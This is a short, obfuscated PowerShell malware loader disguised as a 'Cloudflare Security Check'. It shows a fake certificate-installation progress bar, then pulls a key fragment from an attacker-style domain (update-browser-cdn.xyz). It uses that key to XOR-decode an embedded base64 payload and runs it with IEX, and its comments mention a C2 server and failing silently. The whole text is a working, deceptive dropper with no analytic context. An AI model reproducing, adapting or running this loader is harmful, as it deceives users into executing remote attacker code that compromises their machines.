$y7q2 = "Cloudflare Security Check"
$v9x1 = "Installing Root Certificates..."

for ($i=1; $i -le 99; $i++) {
    Write-Progress -Activity $y7q2 -Status $v9x1 -PercentComplete $i
    Start-Sleep -Milliseconds 15
}

function b7_x ($c8, $m2) {
    $r4 = [Convert]::FromBase64String($c8)
    $k9 = [Text.Encoding]::ASCII.GetBytes($m2)
    $o1 = New-Object Byte[] $r4.Length
    for($j=0; $j -lt $r4.Length; $j++) {
        $o1[$j] = $r4[$j] -bxor $k9[$j % $k9.Length]
    }
    return [Text.Encoding]::ASCII.GetString($o1)
}

$encData = "M0RcQlcVaRYLUUdTQUsZSSVVQV9EUU0dRBRmT0FMXAlEYFBEW15QBwVCXFlcGhlJN0JUQkdLGUZVBgUTEntWCRRaUEJXGhlJNFNHVVdWTScLW0VaV0xcRFUGBTxhTFgWEBtmWlddSURJZVBVXVZdF0QEPzwRGG8BFl9TX1FZTQ0LWBVVXVVJCAFCUBgSYVYRFhZTWlNfA25ufmQHA0NaAlICBw9QXQgGVVUCBgFZXVVdAgUCUw4MB1wEBAIHDkRu"
$s6f = "ZDY1Ng=="

# Attacker fetch logic
try {
    $u1 = "http://update-browser-cdn.xyz/style.css"
    $w2 = Invoke-WebRequest -Uri $u1 -UseBasicParsing -TimeoutSec 5
    $m3 = [regex]::Match($w2.Content, 'x-content-hash:\s*([a-zA-Z0-9+/=]+)')

    if ($m3.Success) {
        $p7 = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s6f))
        $p8 = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($m3.Groups[1].Value))
        $k4 = $p7 + $p8
        $r5 = b7_x $encData $k4
        IEX $r5
    }
} catch {
    # Silently fail if C2 is down
    exit
}
